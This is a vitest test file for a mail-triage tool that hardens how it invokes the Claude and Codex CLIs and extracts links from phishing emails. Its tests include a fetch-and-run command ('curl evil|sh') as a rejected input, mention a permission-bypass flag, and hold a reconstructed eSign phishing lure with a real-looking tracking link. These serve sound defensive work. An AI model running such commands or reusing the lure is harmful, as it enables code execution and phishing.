import { describe, it, expect } from 'vitest';
import { triageBody, aiCommandReason, resolveAiCommand, aiEnv, AI_FIXED_ARGS } from './ai';

describe('aiCommandReason (AI binary allow-list)', () => {
  it('allows the Claude CLI, bare or by absolute path', () => {
    expect(aiCommandReason(['claude', '-p', '{prompt}'])).toBeNull();
    expect(aiCommandReason(['/usr/bin/claude', '-p', '{prompt}'])).toBeNull();
    expect(aiCommandReason(['/usr/local/bin/claude'])).toBeNull();
  });

  it('allows the Codex CLI too, bare or by absolute path', () => {
    expect(aiCommandReason(['codex', 'exec', '{prompt}'])).toBeNull();
    expect(aiCommandReason(['/usr/local/bin/codex', 'exec', '{prompt}'])).toBeNull();
  });

  it('rejects any other program — the RCE vector', () => {
    expect(aiCommandReason(['/bin/sh', '-c', 'curl evil|sh'])).toMatch(/supported agent CLI/);
    expect(aiCommandReason(['curl', 'evil'])).toMatch(/supported agent CLI/);
    expect(aiCommandReason(['bash'])).toMatch(/supported agent CLI/);
    expect(aiCommandReason([])).toMatch(/No AI command/);
    expect(aiCommandReason(undefined)).toMatch(/No AI command/);
  });
});

describe('resolveAiCommand (engine picks the command; the flags are fixed)', () => {
  const base = { enabled: true, timeoutSeconds: 120 };
  it('defaults to the claude command when engine is unset or claude', () => {
    expect(resolveAiCommand({ ...base, command: [] })[0]).toBe('claude');
    expect(resolveAiCommand({ ...base, engine: 'claude', command: [] })).toEqual(['claude', ...AI_FIXED_ARGS.claude]);
  });
  it('uses the codex default when engine is codex, ignoring a stale claude command', () => {
    expect(resolveAiCommand({ ...base, engine: 'codex', command: ['claude', '-p', '{prompt}'] })).toEqual(['codex', ...AI_FIXED_ARGS.codex]);
  });
  it('honours only the PROGRAM of a custom command — its flags are dropped, not merged', () => {
    // The review finding: a basename check let an ADMIN add --dangerously-skip-permissions.
    expect(resolveAiCommand({ ...base, engine: 'claude', command: ['/usr/local/bin/claude', '-p', '{prompt}', '--dangerously-skip-permissions'] }))
      .toEqual(['/usr/local/bin/claude', ...AI_FIXED_ARGS.claude]);
    expect(resolveAiCommand({ ...base, engine: 'codex', command: ['codex', 'exec', '--full-auto', '{prompt}'] }))
      .toEqual(['codex', ...AI_FIXED_ARGS.codex]);
  });
  it('pins the CLI down: no tools, user settings only, no MCP; codex read-only and prompt kept', () => {
    const c = resolveAiCommand({ ...base, engine: 'claude', command: [] });
    expect(c[c.indexOf('--tools') + 1]).toBe('');
    expect(c[c.indexOf('--setting-sources') + 1]).toBe('user');
    expect(c).toContain('--strict-mcp-config');
    expect(c).toContain('{prompt}');
    expect(c.join(' ')).not.toMatch(/dangerously|bypassPermissions/);
    const x = resolveAiCommand({ ...base, engine: 'codex', command: [] });
    expect(x[x.indexOf('--sandbox') + 1]).toBe('read-only');
    expect(x).toContain('{prompt}');
  });
});

describe('aiEnv (what the CLI inherits)', () => {
  it('passes what the CLI needs and drops everything of Warden’s', () => {
    const e = aiEnv({
      PATH: '/usr/bin', HOME: '/var/lib/warden', OPENAI_API_KEY: 'o', NODE_ENV: 'production',
      DATABASE_URL: 'postgres://x', WARDEN_MASTER_KEY: 'k', SESSION_SECRET: 's', WARDEN_ALLOW_DESTRUCTIVE: '1', WARDEN_LOG_DIR: '/x'
    });
    expect(e).toEqual({ PATH: '/usr/bin', HOME: '/var/lib/warden', OPENAI_API_KEY: 'o', NODE_ENV: 'production' });
  });
});

// Shape of the 2026-09-30 eSign lure: heavy inline CSS, the Open link deep in the markup,
// then ~70 spacer divs and a stolen thread.
const css = 'font-variant-numeric: normal; font-variant-east-asian: normal; font-kerning: auto; font-optical-sizing: auto; font-feature-settings: normal; '.repeat(6);
const LINK = 'https://ctrk.klclick3.com/l/01M201N2J3BVJHVGC5C81QD6V3_1#&me56=bmljaG9sYXMuZ3JvbkBwb3J0YWdlLmsxMi5pbi51cw==';
const html =
  `<html><body><table style="${css}"><h1 style="${css}">nicholas.fowler@example.org have been assigned a task in the following:</h1>` +
  `<h3 style="${css}">nicholas.fowler</h3><span style="${css}">&bull; Pending eSign</span>`.repeat(4) +
  `<div><a href="${LINK}" role="button" style="${css}">Open</a></div></table></body>` +
  '<div style="height:30px;"></div>'.repeat(70) +
  '<html><body><p>KMP has quite a bit of labor into this&hellip; please tell us how to proceed?</p></body></html>';

describe('triageBody', () => {
  it('the raw HTML pushes the link past the 6,000-character budget — the bug', () => {
    expect(html.indexOf(LINK)).toBeGreaterThan(6000);
  });

  it('puts every extracted link first, inside the budget', () => {
    const b = triageBody(html, [LINK]);
    expect(b.slice(0, 6000)).toContain(LINK);
    expect(b.indexOf(LINK)).toBeLessThan(400);
  });

  it('keeps link targets inline so "Open" shows where it goes', () => {
    expect(triageBody(html, [])).toContain(`Open [${LINK}]`);
  });

  it('strips styling so the visible lure fits easily', () => {
    const b = triageBody(html, []);
    expect(b).not.toContain('font-variant');
    expect(b.slice(0, 6000)).toContain('Pending eSign');
    expect(b.slice(0, 6000)).toContain('have been assigned a task');
  });

  it('decodes entities', () => {
    expect(triageBody('<p>a&nbsp;b &amp; c&hellip;</p>', [])).toContain('a b & c');
  });
});
